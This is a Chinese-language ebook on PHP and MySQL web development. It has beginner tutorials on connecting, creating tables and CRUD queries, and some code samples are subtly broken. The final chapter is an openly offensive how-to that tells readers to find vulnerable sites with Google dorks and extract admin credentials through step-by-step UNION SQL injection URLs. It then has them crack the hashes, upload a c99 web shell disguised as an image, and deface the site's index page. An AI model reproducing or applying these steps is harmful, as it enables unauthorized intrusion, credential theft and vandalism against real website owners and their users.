# PHP MySQL 编程指南：Web 开发、数据库 & 黑客









## 简介

有多种用于开发网站的脚本语言，而最常用的脚本语言是PHP。它在开发者中非常受欢迎，因为它提供了其他脚本语言中没有的额外功能。它也被称为用于脚本编写的通用语言。它是一种开源脚本，这意味着开发者可以无需付费即可查看脚本代码。PHP最初推出时，其缩写代表Personal home page。但后来已更改为hypertext pre-processor。

脚本语言是用于运行时操作的编写和使用的语言。这些脚本仅被解释，不被编译。这些脚本语言用于软件应用程序和嵌入式系统。

网站位于前端，必须与强大的后端相连接，才能形成完整的产品。为此，使用MySQL将非常有益。MySQL是一种数据库，依赖于该数据库中表之间的关系。这些关系将提高数据库的可靠性以及数据检索的速度。这种组合无疑将把Web应用程序提升到一个新水平。它们有助于创建高度交互的网页，对用户非常有用。这也是一种不仅用户，开发者也能轻松使用的组合。

有许多如Ruby、Drupal、Wordpress等软件包使用MySQL来创建动态网页。动态网页意味着页面输出取决于用户提供的数据。

PHP可以轻松执行数学和布尔运算。由于其简单性，PHP在初学者和高级编码者之间取得了完美的平衡；初学者将拥有一种简单的使用方式，而对于高级编码者，它将提供各种高级功能，他们可以以不同的方式尝试。

## 第 1 章：MySQL简介

MySQL也是一种开源数据库，依赖于表之间的关系。因此它被称为关系数据库，管理它的是关系数据库管理系统，并且是Oracle之后最流行的RDBMS之一。与PHP一样，MySQL有其自身的重要特性，列举其中几项：

- 1. 架构设计：MySQL具有客户端/服务器架构，包含MySQL服务器，该服务器充当客户端和服务器进行交互的媒介。这种交互可以涉及多个客户端。客户端可以是已连接到服务器以检索数据的应用程序。这些可以分布在多台计算机上，也可以来自同一台计算机，即客户端和服务器可以在同一台计算机上工作，也可以来自跨越国界的不同计算机。可以为各种客户端提供高访问权限以访问服务器。
- 2. 高速：由于数据库中大多数表都通过正确的连接相互关联，数据可以被非常快速地检索。这是MySQL最重要的特性，也是其如此受欢迎的原因。
- 3. 与平台无关：与PHP一样，MySQL服务器也可以在多种操作系统上运行，例如Linux、Mac、UNIX、Windows等。
- 4. SQL与MySQL的高兼容性：SQL代表结构化查询语言。它是MySQL数据库支持的一种编程语言。通过结构化查询语言，我们可以创建数据库，即在数据库中创建表、创建它们之间的关系以及创建数据，并使用同一种语言来操作数据。使用同一种结构化查询语言，我们还可以编写称为查询的语句，这些语句可用于检索数据。因此，由于同一种语言可以用于所有事情，学习者只需学习这一种语言就可以轻松操作整个系统。
- 5. 支持开放数据库互连，即ODBC：MySQL通过数据库互连（ODBC）为该计算机操作系统所使用的编程语言提供其数据库的连接。
- 6. 二维数据的存在：有许多系统（如地理信息系统）使用此MySQL，因为它支持二维数据。
- 7. 使用多种API：API代表应用程序编程接口。MySQL可以使用许多API单独开发，这为开发者提供了高度的灵活性。此类应用程序编程接口包括C、Java、C++、Perl、PHP、Python等，这些也可以是客户端程序。

PHP和MySQL是高度独立的语言，可以结合使用以产生各种惊人的输出。这主要由Web开发者完成。在所有Web应用程序中，Web开发者需要处理两个部分：用户界面（也称为前端）和数据库部分（也称为后端）。到目前为止，哪个部分扮演什么角色已经非常清楚。

因此，PHP将帮助开发者开发前端，而后端可以使用MySQL开发。可以使用PHP编写许多程序来执行任务。由于PHP具有高度灵活性，它对Web开发者帮助很大。所谓灵活，是指使用PHP代码，开发者可以将显示网页作为最简单的任务，还可以检查用户通过HTML表单输入的数据。

这些检查非常有价值，因为它们会过滤掉所有不必要的数据，从而有助于提高与应用程序相关的数据库性能。这为应用程序开发者带来了不当的优势。MySQL与PHP还可以通过一个易于构建、易于访问且易于使用的高端网页，执行简单和复杂的数据操作。





## 第 2 章：使用 PHP 连接 MySQL 数据库

### 编写 PHP

编写 PHP 实际上非常简单，因为你不需要任何软件，只需要一个文本编辑器（例如 Windows 中的记事本）。运行它后，你可以编写自己的第一个 PHP 脚本。

### 声明 PHP

PHP 脚本位于 2 个 PHP 标记之间。因此，你的服务器可以将其解析为 PHP。声明代码的不同形式如下：

```php
<?
PHP Code in Here
?>
<?php
PHP Code in Here
?>
<script language="php">
PHP Code in Here
</script>
```

这些方式的作用相同，但我将使用第一种选项（`<?` 和 `?>`）。这样做没有特别原因；不过，你可以使用任何一种选项。但请记住，代码的开始和结束必须使用相同的标记（例如，不能以 `<?` 开头，以 `</script>` 结尾）。

### 打开和关闭连接

从 PHP 打开 MySQL 数据库与 PHP 之间的连接很容易。可以使用 `mysqli_connect()` 函数来完成。与旧版本相比，MySQL 4.1 及更高版本拥有许多新功能。可以通过使用新开发的 MySQLi 扩展来利用这些新功能。MySQLi 扩展表示 MySQL 改进扩展。对于 PHP 5 及更高版本，已包含 MySQLi 扩展。

从 PHP 打开 MySQL 连接的方法如下：

```php
<?php
$dbhost = 'localhost';
$dbuser = 'root';
$dbpass = 'password';
$conn = mysqli_connect($dbhost, $dbuser, $dbpass) or die('Error connecting to MySQL');
$dbname = 'Our_Customers';
mysqli_select_db($conn, $dbname);
?>
```

MySQL 服务器的名称是 `$dbhost`。当 Web 服务器和 MySQL 服务器在同一台机器上时，可以将 `localhost` 或 `127.0.0.1` 用作 `$dbhost` 的值。`$dbuser` 是有效的 MySQL 用户名，`$dbpass` 是有效的 MySQL 密码。连接到 MySQL 后，切勿忘记使用 `mysqli_select_db()` 选择数据库。如果忘记选择数据库，查询或更新语句将无法工作。

有时，你需要向 Web 主机指定 MySQL 服务器名称和端口号。例如，假设 MySQL 服务器名称为 `db.xyz.com`。其端口号为 3306（默认值）。那么上面给出的代码可以修改为：

```php
<?php
$dbhost = 'db.xyz.com:3306';
$dbuser = 'root';
$dbpass = 'password';
$conn = mysqli_connect($dbhost, $dbuser, $dbpass) or die('Error connecting to MySQL');
$dbname = 'Our_Customers';
mysqli_select_db($conn, $dbname);
?>
```

通常，打开数据库连接的例程会单独放在另一个文件中。需要时可以通过包含该文件来打开连接。数据库名称、密码、用户和主机通常分别存储在配置文件中。

`config.php`（存储连接配置）和 `opendb.php`（打开连接）的良好示例如下：

### 源代码：config.php, opendb.php

```php
<?php
$dbhost = 'localhost';
$dbuser = 'root';
$dbpass = 'password';
$dbname = 'Our_Customers';
?>
<?php
$conn = mysqli_connect($dbhost, $dbuser, $dbpass) or die('Error connecting to MySQL');
mysqli_select_db($conn, $dbname);
?>
```

现在，可以按以下方式打开 MySQL 连接：

```php
<?php
include 'config.php';
include 'opendb.php';
?>
```

### 关闭连接：

脚本执行完毕后，打开的连接将被关闭。但建议调用 `mysqli_close()` 函数，以便显式关闭连接。此函数调用也可以放在名为 `closedb.php` 的文件中。

### 源代码：closedb.php

```php
<?php
// All that closedb.php does is
// it closes the MySQL database connection
mysqli_close($conn);
?>
```

由于打开例程、关闭例程和数据库配置都放在单独的文件中，使用 MySQL 的 PHP 脚本如下所示：

```php
<?php
include 'config.php';
include 'opendb.php';
// perform insert, select etc.
include 'closedb.php';
?>
```

因此，可以使用 PHP 打开和关闭 MySQL 连接。

## 第 3 章：使用 PHP 在 MySQL 中创建数据库和表

在使用 MySQL 和 PHP 创建和操作给定数据库之前，让我们先看看在 PHP 中用于处理 MySQL 数据库的扩展。

PHP 5 及更高版本使用扩展来处理 MySQL 数据库。它们如下。

- MySQLi
- PHP Data Objects (PDO)

2012 年，MySQL 扩展从 PHP 中移除，尽管它在早期版本中被使用。MySQLi 和 PDO 都是面向对象的。但 MySQLi 还提供过程式应用程序编程接口。

### 使用 PHP 创建 MySQL 数据库

在 MySQL 中，创建数据库使用 CREATE DATABASE 语句。

下面是一个示例，我们创建名为 'Our_Customers' 的数据库：

### 示例：使用面向对象的 MySQLi 创建数据库

```php
<?php
$servername = "localhost";
$username = "username";
$password = "password";
// create connection
$conn = new mysqli($servername, $username, $password);

// Check connection
if ($conn->connect_error) {
    die("Connection failed: " . $conn->connect_error);
}
// Create database
$sql = "CREATE DATABASE Our_Customers";
if ($conn->query($sql) === TRUE) {
    echo "Database successfully created ";
} else {
    echo "Error creating database: " . $conn->error;
}
$conn->close();
?>
```

创建新数据库时，需要指定主机名（服务器名）、用户名和密码。

### 使用 PHP 创建 MySQL 表：

每个表由行和列组成。在数据库中，每个表都应有其唯一名称。我们在 MySQL 中使用 CREATE TABLE 语句来创建表。

在这里，我们将创建一个名为 "Customers" 的表，包含四个列："customer_id"、"first_name"、"last_name" 和 "email_id"。

```sql
CREATE TABLE Customers (
customer_id INT(7) UNSIGNED AUTO_INCREMENT PRIMARY KEY,
first_name VARCHAR(20) NOT NULL,
last_name VARCHAR(20) NOT NULL,
email_id VARCHAR(60)
);
```

上表中每个列的名称都将指定一种数据类型。

### 什么是数据类型？

数据类型只是数据项最初所属类的表示。例如，所有字母都是字符，属于字符数据类型。数字 '200' 是整数，属于整数数据类型。MySQL 中使用的重要数据类型如下。

| 数据类型 | 用途 |
| :--- | :--- |
| CHAR(y) | 存储长度为 ‘y’ 的字符。长度 ‘y’ 是固定的。使用此数据类型，不能存储字符数少于 ‘y’ 的字符串。 |
| VARCHAR(y) | 存储可变长度的字符，最大长度为 ‘y’。比 CHAR 慢。 |
| TEXT | 存储最多 65,535 个字符的字符串值。 |
| BLOB | 存储二进制大对象。总共可以存储 65,535 个字节。 |
| ENUM(a,b,c...) | 可以使用此数据类型输入值列表。最多可以列出 65,535 个值。 |
| TINYINT(y) | 对于有符号整数，可以存储 -128 到 127 之间的数值；对于无符号整数，可以存储 0 到 255 之间的数值。这里，y 是位数的最大值。 |
| SMALLINT(y) | 可以存储 -32,768 到 32,767 之间的数值。这里，y 是位数的最大大小。 |
| INT(y) | 可以存储 -2,147,483,648 到 2,147,483,647 之间的数值。这里，y 是位数的最大大小。 |
| BIGINT(y) | 可以存储 -9,223,372,036,854,775,808 到 9,223,372,036,854,775,807 之间的数值。这里，y 是位数的最大大小。 |
| DECIMAL(precision,scale) | 可以存储大型小数值。可存储的位数称为精度。小数点后可放置的位数称为标度。例如：654.123 是一个小数点前有 3 位、小数点后有 3 位的数字。 |
| FLOAT(precision,scale) | 可以存储小的分数值。精度是指可存储的总位数。标度是指小数点后的位数。 |
| DATE() | 此数据类型存储年、月、日格式 |
| TIME() | 存储小时、分钟和秒格式的时间 |
| TIMESTAMP() | 可以同时存储日期和时间值 |





在指定数据类型后，可以为列指定完整性约束。

- PRIMARY KEY：主键只不过是表中每条记录唯一的值。主键为记录建立唯一标识。当应用于列时，它不允许空值或重复值。它在表中只能出现一次。
- NOT NULL：不能向列中添加空值。
- DEFAULT：默认约束将指定必须出现在列中的默认值。当未给定指定值时，将设置默认值。
- UNSIGNED：此约束将数据存储限制为仅正整数和零。
- AUTO_INCREMENT：这将自动添加新记录，并使字段值从1开始自动递增。

每个表都应指定一个主键。列'customer_id'是表'customers'中的主键。

以下示例演示了如何在PHP中创建表。

Example: Using Object oriented MySQLi to create a table:

```php
<?php
$servername = "localhost";
$username = "username";
$password = "password";
$dbname = "Our_Customers";
// create connection
$conn = new mysqli($servername, $username, $password,
$dbname);
// Check connection
if ($conn->connect_error) {
    die("Connection failed: " . $conn->connect_error);
}
// create table
$sql = "CREATE TABLE Customers (
customer_id INT(7) UNSIGNED AUTO_INCREMENT PRIMARY KEY,
first_name VARCHAR(20) NOT NULL,
last_name VARCHAR(20) NOT NULL,
email_id VARCHAR(60)
)";
if ($conn->query($sql) === TRUE) {
    echo "Table Customers successfully created ";
} else {
    echo "Error creating table: ". $conn->error;
}
$conn->close();
?>
```

### 使用 PHP 将数据插入 MySQL 表

### INSERT INTO语句:

有时我们可能需要将数据插入到已存在的表中。
我们可以使用INSERT INTO语句向表中插入新记录。向MySQL表插入数据时，需要遵循一系列规则。它们是。

- SQL查询应在PHP中加引号
- 查询中存在的字符串值应加引号。
- 数值不应加引号。
- 单词NULL不应加引号。

Here is the syntax for inserting data.

```sql
INSERT INTO table_name (column1, column2, column3,...)
VALUES (value1, value2, value3,...);
```

在上一章中，我们创建了一个包含4列的表"customers"。使用INSERT INTO语句，我们可以向该表添加数据。我们可以使用以下示例。

在上一章中，我们创建了一个名为“Customers”的表，包含四列，分别是“customer_id”、“first_name”、“last_name”和“email_id”。我们可以使用以下示例向表中输入数据：

Example: Using Object oriented MySQLi to insert data into a table:

```php
<?php
$servername = "localhost";
$username = "username";
$password = "password";
$dbname = "Our_Customers";
// create connection
$conn = new mysqli($servername, $username, $password,
$dbname);
// Check connection
if ($conn->connect_error) {
    die("Connection failed: " . $conn->connect_error);
}

$sql = "INSERT INTO Customers (first_name, last_name, email_id)
VALUES ('pete', 'henry', 'petehenry@gmail.com')";
$sql = "INSERT INTO Customers (first_name, last_name, email_id)
VALUES ('shanks', 'Watson', 'shanksWatson@gmail.com')";
$sql = "INSERT INTO Customers (first_name, last_name, email_id)
VALUES ('luffy', 'Abrol', 'luffyAbrol@gmail.com')";

if ($conn->multi_query($sql) === TRUE) {
    echo "New record successfully created";
} else {
    echo "Error: " . $sql . "<br>" . $conn->error;
}

$conn->close();
?>
```

After inserting the rows, the table "Customers" looks as follows:

| customer_id | first_name | last_name | email_id |
|---|---|---|---|
| 1 | pete | henry | petehenry@gmail.com |
| 2 | shanks | Watson | shanksWatson@gmail.com |
| 3 | luffy | Abrol | luffyAbrol@gmail.com |

## 第 4 章：使用 PHP 显示和操作 MySQL 数据库中的数据

### 使用 PHP 从 MySQL 数据库显示数据

要从表中选择数据，我们使用SELECT语句。SELECT语句的语法如下。

```sql
SELECT column1, column2... FROM table_name;
```

我们使用'*'字符来选择表中的所有列。

```sql
SELECT * FROM table_name;
```

即将展示的示例突出显示了从"customers"表中选择的列customers_id和first_name。

Example: Using Object oriented MySQLi for selecting data from a table:

```php
<?php
$servername = "localhost";
$username = "username";
$password = "password";
$dbname = "Our_Customers";
// Create connection
$conn = new mysqli($servername, $username, $password, $dbname);
// Check connection
if ($conn->connect_error) {
    die("Connection failed: " . $conn->connect_error);
}
$sql = "SELECT customer_id, first_name FROM Customers";
$result = $conn->query($sql);
if ($result->num_rows > 0) {
// output data of each row
while($row = $result->fetch_assoc()) {
    echo "Customer_id: " . $row["customer_id"]. " - First_Name: " . $row["first_name"]. "<br>";
} else {
    echo "0 results";
}
$conn->close();
?>
```

The output is as follows:
Customer_id: 1 - First_Name: pete
Customer_id: 2 - First_Name: shanks
Customer_id: 3 - First_Name: luffy

### 使用 PHP 从 MySQL 表中删除数据

### DELETE STATEMENT:

要删除表中的记录，可以使用DELETE语句。使用DELETE语句的语法如下。

```sql
DELETE FROM table_name
WHERE some_column = some_value;
```

上面WHERE子句中指定了条件。只有满足条件的记录才会被删除。

Here is the "customers" table from our database:

| customer_id | first_name | last_name | email_id |
|---|---|---|---|
| 1 | Pete | Henry | PeteHenry@gmail.com |
| 2 | Shanks | Watson | ShanksWatson@gmail.com |
| 3 | Luffy | Abrol | LuffyAbrol@gmail.com |

Example: Using Object oriented MySQLi to delete records from a table:

The following example the records with the customer_id=2 will be deleted

```php
<?php
$servername = "localhost";
$username = "username";
$password = "password";
$dbname = "Our_Customers";
// Create connection
$conn = new mysqli($servername, $username, $password,
$dbname);
// Check connection
if ($conn->connect_error) {
    die("Connection failed: " . $conn->connect_error);
}
// sql to delete a record
$sql = "DELETE FROM Customers WHERE customer_id=2";
if ($conn->query($sql) === TRUE) {
    echo "Record successfully deleted ";
} else {
    echo "Error deleting record: " . $conn->error;
}
$conn->close();
?>
```

The modified "Customers" table will now look like:

| customer_id | first_name | last_name | email_id |
|---|---|---|---|
| 1 | Pete | Henry | PeteHenry@gmail.com |
| 3 | Luffy | Abrol | LuffyAbrol@gmail.com |

### 使用 PHP UPDATE 语句更新 MySQL 表中的记录:

有时我们可能需要更新表中现有的数据。在这种情况下，我们使用UPDATE语句。

使用UPDATE语句更新表中数据的语法如下

```sql
UPDATE table_name
SET column1=value, column2=value2,...
WHERE some_column=some_value;
```
Only the records which satisfy the given condition that is specified in the WHERE clause will be updated.

Here is the "customers" table:

| customer_id | first_name | last_name | email_id |
|---|---|---|---|
| 1 | pete | henry | petehenry@gmail.com |
| 2 | shanks | Watson | shanksWatson@gmail.com |
| 3 | luffy | Abrol | luffyAbrol@gmail.com |

Example: Using Object oriented MySQLi to update records in a table:

The following example updates the name Pete Henry to Pete Ellison and the email id to peteEllison@gmail.com from the original table:

```php
<?php
$servername = "localhost";
$username = "username";
$password = "password";
$dbname = "Our_Customers";
// Create connection
$conn = new mysqli($servername, $username, $password,
$dbname);
// Check connection
if ($conn->connect_error) {
    die("Connection failed: " . $conn->connect_error);
}
```





```sql
$sql = "UPDATE Customers SET last_name='Ellison',email_id='peteEllison@gmail.com' WHERE customer_id=1";
if ($conn->query($sql) == TRUE) {
echo "Record successfully updated";
} else {
echo "Error updating record: " . $conn->error;
}
$conn->close();
?>
```

Customer 表现在如下所示：

| customer_id | first_name | last_name | email_id |
|---|---|---|---|
| 1 | pete | Ellison | peteEllison@gmail.com |
| 2 | shanks | Watson | shanksWatson@gmail.com |
| 3 | luffy | Abrol | luffyAbrol@gmail.com |

## 第 5 章：使用 SQL 和 PHP 脚本攻击网站

### 什么是 SQL 注入？

SQL 注入是一种著名且广泛使用的黑客攻击方法。这种方法允许未经授权的人访问网站的数据库。通过这种方法，攻击者可以获取网站数据库中的所有数据。

使用 SQL 注入，攻击者可以

- 绕过登录
- 修改网站内容
- 访问机密数据
- 关闭 MySQL 服务器

您可以按照以下步骤实现 SQL 注入

### 步骤 1：查找易受攻击的网站：

您可以借助 Google Dork 列表找到一些易受攻击的网站。Google Dork 不断使用其搜索技巧搜索易受攻击的网站。您可以找到许多在 Google 中搜索的技巧。

在这里，为了查找易受攻击的网站，我们将使用 "inurl:" 命令。

下面是一些示例

```
inurl:index.php?id=
inurl:gallery.php?id=
inurl:article.php?id=
inurl:pageid=
```

如何使用？

当您将上述任何命令复制并粘贴到 Google 中时，您将获得一个网站列表。然后，您需要逐个访问每个网站来检查其漏洞。

### 1). 检查漏洞

假设有一个易受攻击的网站。它看起来如下所示。

http://www.site.com/news.php?id=5

您可以通过在 URL 末尾添加内容来检查网站是否存在漏洞。例如

那将是 http://www.site.com/news.php?id=5'

当您收到类似“You have an error in your SQL syntax; check the manual that corresponds to your MySQL server version for the right etc...”或类似的错误消息时，您可以说该网站存在漏洞。

### 2). 查找列数

我们使用 ORDER BY 语句来查找列数。我们可以不断增加数字，直到收到错误。

http://www.site.com/news.php?id=5 order by 1/* <- 无错误

http://www.site.com/news.php?id=5 order by 2/* <- 无错误

http://www.site.com/news.php?id=5 order by 3/* <- 无错误

http://www.site.com/news.php?id=5 order by 4/* <- 错误

在上述尝试中，第四次尝试出现了错误。这意味着它有 3 列。

### 3). 检查 UNION 函数

要在单个 SQL 语句中选择更多数据，可以使用 UNION 函数。

http://www.site.com/news.php?id=5 union all select 1,2,3/*

（我们已经从上一部分知道有 3 列）

如果可以在屏幕上看到数字，则表示 UNION 工作正常。

### 4). 检查 MySQL 版本

该网站的地址现在如下所示：http://www.site.com/news.php?id=5 union all select 1,2,3/*

假设屏幕上显示数字 2，现在要检查版本，我们将把数字 2 替换为 '@@version' 或 'version()'

添加 @@version 后，地址将如下所示：http://www.site.com/news.php?id=5 union all select 1,@@version,3/*

这将显示类似 1.1.56-log 的内容。这是 MySQL 的版本。

### 5). 获取表名和列名

如果发现的 MySQL 版本小于 5，则必须猜测表名和列名。

一些常见的表名包括 admin/s、user/s、member/s 等。

一些常见的列名包括：username、user_name、usr、user、pass、pwd、password 等。

即

http://www.site.com/news.php?id=5 union all select 1,2,3 from admin/*

如果仍然可以在屏幕上看到数字，则表示该表存在。

在这里，我们可以使用以下地址检查列名。

```
http://www.site.com/news.php?id=5 union all select 1,username,3
from admin/*
```

这将是一种试错方法，直到您找到列名。
如果成功，您将在屏幕上看到一个用户名。现在
如果您想检查任何其他列，只需在代码中添加该单词并检查。

```
http://www.site.com/news.php?id=5 union all select 1, any name, 3
from admin/*
```

使用此方法，您将获得用户名和密码。您可以使用
它们以管理员身份登录。

如果您无法猜测表名，可以尝试 mysql.user（默认）。

### 6). MySQL 5 及以上版本

上述过程仅适用于 MySQL 5 之前的版本。
现在对于大于 5 的版本，我们将需要
information_schema。information_schema 是
保存数据库中所有表和列的内容。您可以使用
table_name 用于表，以及 information_schema.tables，如下
地址所示。

```
http://www.site.com/news.php?id=5
```

我们可以通过替换带有 table_name 的行中的数字 2，从 information_schema.tables 中获取第一个表

要列出所有表，必须在查询末尾添加 LIMIT。现在地址将如下所示

```
http://www.site.com/news.php?id=5 union all select 1,
table_name,3 from information_schema.tables limit 0,1/*
```

值 0,1 将查看第一个表。对于第二个表，您
应将 limit 从 0,1 更改为 1,1。

```
http://www.site.com/news.php?id=5 union all select 1,
table_name,3 from information_schema.tables limit 1,1/*
```

将显示第二个表。现在对于第三个表，我们应将 limit 设置为 2, 1。

http://www.site.com/news.php?id=5 union all select 1, table_name,3 from information_schema.tables limit 2,1/*

在获得任何有用内容之前，我们应不断增加。您可以使用相同的方法来获取列名。

要获取列名，我们使用 column_name 和 information_schema.columns

例如：

```
http://www.site.com/news.php?id=5 union all select 1,column_name,3 from information_schema.columns limit 0,1/*
```

对于第 2 列，您应将 limit 更改为 1,1。

```
http://www.site.com/news.php?id=5 union all select 1,column_name,3 from information_schema.columns limit 1,1/*
```

在找到一些重要列之前，您应不断增加。

第 2 列已显示，因此请继续增加，直到获得类似

Username, user, password, login, pass, password 等...

如果您希望显示特定表（where 子句）中的颜色名称，请使用此查询。

假设我们找到了表 'users'。

```
http://www.site.com/news.php?id=5 union all select 1,column_name,3 from information_schema.columns where table_name='users'/*
```

这将显示表 'users' 中的列名。并且通过使用 LIMIT，可以列出所有列。

注意：如果 magic quotes 已启用，这将不起作用。

假设我们找到了列 user、pass 或 password 以及 email。

将所有内容组合起来以完成查询。您可以使用 concat()。

```
http://www.site.com/news.php?id=5 union all select 1,concat(user,0x3a,pass,0x3a,email) from users/*
```

这里我们将从 'user' 表中获取 user:pass:email。

虽然某些网站直接显示密码，但大多数网站使用 MD5 对其进行加密。在这种情况下，您将需要破解哈希以获取密码。

您可以使用以下三种方法之一破解密码。

- 1. 您可以在网上查看哈希是否已被破解。

Download: http://www.md5decrypter.co.uk

- 2. 您可以借助此网站破解密码

Download: http://www.milw0rm.com/cracker/insert.php

http://passcracking.com/index.php

- 3. 您可以使用名为 MD5 的破解软件。使用 MD5 破解软件：

Download: http://rapidshare.com/files/13696796...CF_2.10_2b.rar

Password = OwlsNest

### 2). 篡改网站

您可以使用密码以管理员身份登录网站。查找管理面板有三种可用方法

- 1) 您可以使用 admin finder 网站

```
Code:http://4dm1n.houbysoft.com/
```

- 2) 可以使用 admin finder 软件来查找管理员。

```
Code:http://rapidshare.com/files/248020485/adminfinder.rar
```





登录后即可开始上传图片。使用网站的上传功能，您现在可以将 shell 上传到网站。

您可以在此处下载 shell：http://rapidshare.com/files/248023722/c99.rar

解压 c99.rar 文件以获取 c99.php 文件。上传该 PHP 文件。

某些网站不允许上传 PHP 文件。在这种情况下，您可以将文件重命名为 c99.php.gif 然后上传。

上传后，访问 http://www.site.com/images（在许多网站中，图片将保存在此目录。如果不是，您需要猜测目录）

现在查找 c99.php 或 c99.php.gif。单击文件将其选中。

现在您将看到一个大型控制面板。您现在可以访问该网站。

您可以使用自己的文件替换 index.html 文件。

单击注销以完成您的操作。现在，访问该网站的人也将看到您添加的页面。

通过这种方式，您可以入侵易受攻击的网站，并利用它们显示您的消息。

## 结论：

希望本书能让您对 MySQL 和 PHP 的功能有基本了解。本书还教您如何高效地协同工作，以生成具有高用户交互性的动态网页，以及如何利用它们入侵网站。

书中提供了大量带有 MySQL 查询的示例 PHP 程序，以帮助读者理解 PHP 和 MySQL 如何融合并相互补充。在必要时，程序末尾提供了输出，以帮助读者理解程序如何影响数据库。本书还包含用于入侵网站的示例代码。

希望您觉得本书内容丰富；感谢您选择它。

